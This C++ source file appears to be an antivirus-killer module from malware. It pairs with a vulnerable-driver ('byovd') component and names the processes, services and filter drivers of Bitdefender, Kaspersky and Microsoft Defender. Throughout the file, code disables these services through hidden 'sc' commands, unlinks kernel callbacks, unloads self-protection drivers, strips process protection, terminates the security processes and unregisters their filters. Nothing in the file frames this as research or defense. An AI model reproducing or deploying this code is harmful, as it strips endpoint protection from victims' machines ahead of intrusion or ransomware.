#include <windows.h>
#include <tlhelp32.h>
#include <string>
#include <vector>
#include "byovd.h"
#include "avkill.h"

static const wchar_t* kProcs[] = {
    L"vsserv.exe", L"bdservicehost.exe", L"bdagent.exe", L"bdredline.exe", L"bdntwrk.exe", L"bdhkm.exe",
    L"avp.exe", L"avpui.exe", L"kavfs.exe", L"kavfswp.exe", L"ksde.exe", L"klnagent.exe",
    L"MsMpEng.exe", L"MsSense.exe", L"SecurityHealthService.exe",
};
static const wchar_t* kSvc[] = {
    L"VSSERV", L"BDAuxSrv", L"BDFileServ", L"BDSec", L"BDSandBox", L"bdvedisk", L"BDRedline",
    L"trufos", L"bdselfpr", L"bdfndisf6", L"bddevflt", L"atc", L"gemma", L"bdfileprof",
    L"avc3", L"bdsandbox",
    L"AVP", L"klif", L"klhk", L"klflt", L"klkbdflt", L"klmouflt", L"klpnpflt", L"klupd",
    L"kldisk", L"klbackupflt", L"KSDE", L"klnagent",
    L"WinDefend", L"WdNisSvc", L"WdFilter", L"Sense", L"SecurityHealthService",
};
static const wchar_t* kFlt[] = {
    L"trufos", L"bdfndisf6", L"bddevflt", L"atc", L"bdfileprof", L"avc3", L"bdsandbox",
    L"klif", L"klflt", L"klbackupflt", L"klpnpflt", L"kldisk", L"WdFilter",
};
static const wchar_t* kSelfDef[] = { L"klhk", L"bdselfpr", L"trufos" };

static DWORD FindPid(const wchar_t* n) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{ sizeof(pe) }; DWORD pid = 0;
    if (Process32FirstW(s, &pe))
        do { if (!_wcsicmp(pe.szExeFile, n)) { pid = pe.th32ProcessID; break; } }
        while (Process32NextW(s, &pe));
    CloseHandle(s); return pid;
}

static void Run(const std::wstring& c) {
    std::vector<wchar_t> buf(c.begin(), c.end()); buf.push_back(0);
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}

bool AvAlive() {
    for (auto* n : kProcs) if (FindPid(n)) return true;
    return false;
}

bool ServicesIntact() {
    for (auto* s : kSvc) {
        std::wstring k = L"SYSTEM\\CurrentControlSet\\Services\\";
        for (auto* q = s; *q; q++) k.push_back(*q);
        DWORD v = 0, sz = sizeof(v), t = REG_DWORD;
        if (RegGetValueW(HKEY_LOCAL_MACHINE, k.c_str(), L"Start", RRF_RT_REG_DWORD, &t, &v, &sz) == ERROR_SUCCESS)
            if (v != 4) return true;
    }
    return false;
}

bool AvDisableServices() {
    for (auto* s : kSvc) {
        Run(std::wstring(L"sc config ") + s + L" start= disabled");
        Run(std::wstring(L"sc failure ") + s + L" reset= 0 actions= \"\"");
        Run(std::wstring(L"sc stop ") + s);
    }
    return true;
}

// one-way: callbacks -> selfdef -> services -> kill -> filters
bool AvKillAll(int rounds) {
    KUnlinkCallbacks();
    for (auto* s : kSelfDef) KUnloadDriverByName(s);
    AvDisableServices();

    bool any = false;
    for (int r = 0; r < rounds; r++) {
        for (auto* n : kProcs) {
            DWORD pid = FindPid(n);
            if (!pid) continue;
            KUnprotectPid(pid, n);
            HANDLE h = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
            if (!h) continue;
            TerminateProcess(h, 0);
            WaitForSingleObject(h, 2000);
            CloseHandle(h);
            any = true;
        }
        Sleep(600);
    }
    for (auto* f : kFlt) KFltUnregister(f);
    return any;
}